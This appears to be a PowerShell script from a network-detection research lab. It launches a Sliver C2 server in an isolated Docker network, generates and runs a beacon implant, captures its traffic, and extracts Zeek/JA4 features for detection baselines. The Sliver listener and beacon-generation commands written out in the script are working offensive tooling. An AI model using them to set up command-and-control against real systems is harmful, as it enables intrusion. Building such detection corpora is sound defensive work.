param(
    [string]$Run = "sliver-https-v1",
    [ValidateSet("https", "mtls")]
    [string]$Transport = "https",
    [int]$Seconds = 5,
    [int]$Jitter = 20,
    [int]$DurationSec = 120,
    [string]$SliverImage = "covertbench-sliver",
    [string]$ZeekImage = "covertbench-zeek"
)

$ErrorActionPreference = "Stop"
$RepoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..\..")).Path
$SliverDir = Join-Path $RepoRoot "corpora\sliver"
$CapDir = Join-Path $RepoRoot "captures\$Run"
$LogsDir = Join-Path $CapDir "logs"

New-Item -ItemType Directory -Force -Path $CapDir, $LogsDir | Out-Null

$netName = "covertbench-sliver-lab"
$volName = "covertbench-sliver-bin-$Run"
$srvName = "covertbench-sliver-srv-$Run"
$capName = "covertbench-sliver-cap-$Run"
$cliName = "covertbench-sliver-cli-$Run"

function Invoke-Checked {
    param([string]$File, [string[]]$ArgList)
    & $File @ArgList
    if ($LASTEXITCODE -ne 0) {
        throw "Command failed ($LASTEXITCODE): $File $($ArgList -join ' ')"
    }
}

function Remove-DockerQuiet {
    param([string[]]$ArgList)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    try {
        & docker @ArgList *> $null
    } finally {
        $ErrorActionPreference = $prev
    }
}

function Test-DockerImage {
    param([string]$ImageName)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    try {
        & docker image inspect $ImageName *> $null
        return ($LASTEXITCODE -eq 0)
    } finally {
        $ErrorActionPreference = $prev
    }
}

$dockerArch = "amd64"
$prevEAP = $ErrorActionPreference
$ErrorActionPreference = "Continue"
try {
    $rawArch = (& docker info --format '{{.Architecture}}' 2>$null | Out-String).Trim()
    if ($LASTEXITCODE -eq 0 -and $rawArch -match "arm64|aarch64") {
        $dockerArch = "arm64"
    }
} finally {
    $ErrorActionPreference = $prevEAP
}

try {
    Remove-DockerQuiet @("rm", "-f", $cliName, $capName, $srvName)
    Remove-DockerQuiet @("network", "rm", $netName)
    Remove-DockerQuiet @("volume", "rm", "-f", $volName)

    if (-not (Test-DockerImage $SliverImage)) {
        Write-Host "Building $SliverImage..."
        Invoke-Checked "docker" @("build", "-f", (Join-Path $SliverDir "Dockerfile.sliver"), "-t", $SliverImage, $SliverDir)
    }

    Invoke-Checked "docker" @("network", "create", "--driver", "bridge", "--internal", $netName)
    Invoke-Checked "docker" @("volume", "create", $volName)

    Write-Host "Starting air-gapped Sliver C2 server ($Transport, --internal network)..."
    Invoke-Checked "docker" @(
        "run", "-d",
        "--name", $srvName,
        "--network", $netName,
        "--network-alias", "covert-srv",
        "-v", "${volName}:/out",
        $SliverImage,
        "sliver-server", "daemon"
    )

    Start-Sleep -Seconds 3

    Write-Host "Configuring listener and compiling offline Linux/$dockerArch beacon inside ephemeral Docker volume..."
    $listenCmd = if ($Transport -eq "https") { "https --lhost 0.0.0.0 --lport 443" } else { "mtls --lhost 0.0.0.0 --lport 443" }
    $genFlag = if ($Transport -eq "https") { "--http https://covert-srv:443" } else { "--mtls covert-srv:443" }
    $setupScript = @"
set -euo pipefail
sliver-server operator --name lab --lhost 127.0.0.1 --permissions all --output stdout > /tmp/lab.cfg
cat > /tmp/setup.rc <<'EOF'
$listenCmd
generate beacon $genFlag --os linux --arch $dockerArch --seconds $Seconds --jitter $Jitter --skip-symbols --save /out/implant
exit
EOF
sliver-client --config /tmp/lab.cfg --rc /tmp/setup.rc
chmod +x /out/implant
ls -lh /out/implant
"@ -replace "`r", ""
    Invoke-Checked "docker" @("exec", $srvName, "bash", "-c", $setupScript)

    Write-Host "Starting tcpdump sidecar on Sliver server network (tcp port 443)..."
    Invoke-Checked "docker" @(
        "run", "-d",
        "--name", $capName,
        "--network", "container:$srvName",
        "--cap-add", "NET_RAW",
        "--cap-add", "NET_ADMIN",
        "-v", "${CapDir}:/cap",
        $ZeekImage,
        "tcpdump", "-i", "eth0", "-s", "0", "--immediate-mode", "-U", "-w", "/cap/traffic.pcap", "tcp port 443"
    )

    Start-Sleep -Seconds 2

    Write-Host "Detonating Sliver $Transport beacon inside air-gapped client container for ${DurationSec}s..."
    $startedUtc = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
    Invoke-Checked "docker" @(
        "run", "--rm",
        "--name", $cliName,
        "--network", $netName,
        "-v", "${volName}:/implant:ro",
        $ZeekImage,
        "bash", "-c", "timeout -s TERM $DurationSec /implant/implant || true"
    )

    Start-Sleep -Seconds 2
    Remove-DockerQuiet @("stop", "-s", "INT", $capName)

    $manifest = [ordered]@{
        schema_version = "1.0"
        kind           = "sliver-c2-baseline"
        timestamp_utc  = $startedUtc
        sliver_image   = $SliverImage
        transport      = $Transport
        beacon_seconds = $Seconds
        beacon_jitter  = $Jitter
        duration_sec   = $DurationSec
        network_mode   = "docker-internal-airgapped"
    } | ConvertTo-Json -Depth 4
    Set-Content -Path (Join-Path $CapDir "sliver-manifest.json") -Value ($manifest + "`n") -Encoding UTF8
} finally {
    Remove-DockerQuiet @("rm", "-f", $cliName, $capName, $srvName)
    Remove-DockerQuiet @("network", "rm", $netName)
    Remove-DockerQuiet @("volume", "rm", "-f", $volName)
}

Write-Host "Running offline Zeek + JA4..."
Invoke-Checked "powershell" @(
    "-ExecutionPolicy", "Bypass",
    "-File", (Join-Path $RepoRoot "scripts\lab.ps1"),
    "zeek-run",
    "-Pcap", "captures/$Run/traffic.pcap",
    "-OutDir", "captures/$Run/logs"
)

$probeExe = Join-Path $RepoRoot "bin\probe.exe"
if (-not (Test-Path $probeExe)) {
    Invoke-Checked "powershell" @("-ExecutionPolicy", "Bypass", "-File", (Join-Path $RepoRoot "scripts\lab.ps1"), "build")
}

Write-Host "Extracting FlowFeatures JSON..."
Invoke-Checked $probeExe @(
    "-logs", $LogsDir,
    "-pcap", (Join-Path $CapDir "traffic.pcap"),
    "-out", (Join-Path $CapDir "features.json")
)

Write-Host "Done: captures/$Run/traffic.pcap and captures/$Run/features.json (ephemeral implant volume destroyed)."
